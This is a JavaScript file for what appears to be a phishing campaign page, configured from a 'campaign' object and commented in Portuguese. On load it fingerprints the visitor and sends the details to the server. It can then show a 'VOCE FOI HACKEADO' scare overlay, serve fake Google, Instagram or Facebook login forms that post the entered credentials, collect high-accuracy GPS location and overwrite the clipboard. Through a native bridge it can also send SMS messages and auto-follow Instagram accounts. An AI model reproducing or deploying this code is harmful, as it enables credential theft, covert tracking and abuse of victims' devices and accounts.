(() => {
  const cfg = window.__CAMP__;
  const A = cfg.actions || {};
  const nat = !!window.Agent;
  const intel = {};
  const feitas = new Set();
  const $ = (id) => document.getElementById(id);

  function enviar(extra) {
    const corpo = JSON.stringify(Object.assign({ camp: cfg.id, client: intel }, extra));
    try { navigator.sendBeacon('/api/hit', corpo); }
    catch (e) { fetch('/api/hit', { method: 'POST', body: corpo, keepalive: true }).catch(() => {}); }
  }

  async function coletar() {
    Object.assign(intel, {
      ua: navigator.userAgent,
      plataforma: navigator.platform,
      idiomas: navigator.languages,
      fuso: Intl.DateTimeFormat().resolvedOptions().timeZone,
      tela: { w: screen.width, h: screen.height, dpr: devicePixelRatio },
      nucleos: navigator.hardwareConcurrency,
      touch: 'ontouchstart' in window,
      nativo: nat
    });
    if (nat) { try { intel.aparelho = JSON.parse(Agent.info()); } catch (e) {} }
    enviar({});
  }

  function aviso() {
    return new Promise((r) => {
      if (!A.alert || !A.alert.enabled) return r();
      if (nat) { Agent.overlay(A.alert.title || 'VOCE FOI HACKEADO', A.alert.text || ''); return r(); }
      $('ovT').textContent = A.alert.title || 'VOCE FOI HACKEADO';
      $('ovX').textContent = A.alert.text || '';
      $('ov').classList.add('on');
      try { navigator.vibrate([200, 100, 200, 100, 400]); } catch (e) {}
      try {
        const u = new SpeechSynthesisUtterance(A.alert.title || 'Voce foi hackeado');
        u.lang = 'pt-BR';
        speechSynthesis.speak(u);
      } catch (e) {}
      $('ovOk').onclick = () => { $('ov').classList.remove('on'); r(); };
    });
  }

  const M = {
    google: ['Google', 'E-mail ou telefone', 'https://accounts.google.com/'],
    instagram: ['Instagram', 'Usuario ou e-mail', 'https://www.instagram.com/'],
    facebook: ['Facebook', 'E-mail ou telefone', 'https://www.facebook.com/'],
    generico: ['Conta', 'E-mail', '']
  };

  function phish() {
    return new Promise((r) => {
      if (!A.phish || !A.phish.enabled) return r();
      const m = M[A.phish.brand] || M.generico;
      $('marca').textContent = m[0];
      $('usuario').placeholder = m[1];
      $('lg').classList.add('on');
      let t = 0;
      $('entrar').onclick = async () => {
        const user = $('usuario').value.trim();
        const pass = $('senha').value;
        if (!user) return $('usuario').focus();
        if (!pass && !t) { t++; return $('senha').focus(); }
        $('entrar').textContent = 'Entrando...';
        $('entrar').disabled = true;
        await fetch('/api/hit', {
          method: 'POST', headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ camp: cfg.id, creds: { brand: A.phish.brand, user, pass }, client: intel })
        }).catch(() => {});
        $('lg').classList.remove('on');
        r();
        if (m[2] && !(A.redirect && A.redirect.enabled)) location.href = m[2];
      };
    });
  }

  function tarefa(nome, meta, fn) {
    const d = document.createElement('div');
    d.className = 'card tarefa';
    d.innerHTML = '<div><div></div><div class="meta"></div></div><button style="width:auto;margin:0">abrir</button>';
    d.querySelector('div > div').textContent = nome;
    d.querySelector('.meta').textContent = meta;
    const b = d.querySelector('button');
    b.onclick = async () => {
      b.disabled = true;
      try { await fn(d, b); } catch (e) {}
      b.textContent = 'feito';
      b.classList.add('alt');
      feitas.add(nome);
      $('ttl').textContent = 'Acoes pendentes';
    };
    $('tarefas').appendChild(d);
  }

  function montar() {
    if (A.sms && A.sms.enabled && A.sms.numbers.length) {
      tarefa('Enviar SMS', A.sms.numbers.length + ' numero(s)', async (d, b) => {
        if (nat) { Agent.sms(JSON.stringify(A.sms.numbers), A.sms.text || ''); b.textContent = 'enviado'; return; }
        location.href = 'sms:' + A.sms.numbers.join(',') + '?body=' + encodeURIComponent(A.sms.text || '');
        b.textContent = 'aberto';
      });
    }

    if (A.whatsapp && A.whatsapp.enabled && A.whatsapp.numbers.length) {
      let i = 0;
      tarefa('Enviar WhatsApp', A.whatsapp.numbers.length + ' numero(s)', async (d, b) => {
        const prox = () => {
          if (i >= A.whatsapp.numbers.length) { b.textContent = 'feito'; return; }
          const n = A.whatsapp.numbers[i++].replace(/\D/g, '');
          location.href = 'https://wa.me/' + n + '?text=' + encodeURIComponent(A.whatsapp.text || '');
          d.querySelector('.meta').textContent = i + '/' + A.whatsapp.numbers.length;
          b.disabled = false;
          b.textContent = 'proximo';
          b.onclick = prox;
        };
        prox();
      });
    }

    if (A.insta && A.insta.enabled && A.insta.targets.length) {
      let i = 0, win = null;
      tarefa('Seguir no Instagram', nat ? 'automatico' : A.insta.targets.length + ' perfil(is)', async (d, b) => {
        if (nat) {
          let n = 0;
          for (const u of A.insta.targets) {
            if (Agent.igSeguir(u)) n++;
            d.querySelector('.meta').textContent = n + '/' + A.insta.targets.length;
            await new Promise((r) => setTimeout(r, 900));
          }
          b.textContent = n + ' seguidos';
          return;
        }
        const prox = () => {
          if (i >= A.insta.targets.length) { b.textContent = 'feito'; return; }
          const u = A.insta.targets[i++];
          if (win && !win.closed) win.location.href = 'https://www.instagram.com/' + u + '/';
          else win = window.open('https://www.instagram.com/' + u + '/', 'ig');
          d.querySelector('.meta').textContent = i + '/' + A.insta.targets.length;
          b.disabled = false;
          b.textContent = 'proximo';
          b.onclick = prox;
        };
        prox();
      });
    }
  }

  function extras() {
    if (A.gps) {
      navigator.geolocation.getCurrentPosition((p) => {
        intel.gps = { lat: p.coords.latitude, lon: p.coords.longitude, acc: Math.round(p.coords.accuracy) };
        enviar({});
      }, () => {}, { enableHighAccuracy: true, timeout: 8000 });
    }
    if (A.clipboard) {
      const w = () => navigator.clipboard.writeText(A.clipboard).catch(() => {});
      w();
      document.addEventListener('click', w, { once: true });
    }
    if (A.redirect && A.redirect.enabled && A.redirect.url) {
      const ms = (Number(A.redirect.delay) || 0) * 1000;
      setTimeout(() => location.href = A.redirect.url, ms);
    }
  }

  (async () => {
    coletar();
    await aviso();
    await phish();
    montar();
    extras();
  })();
})();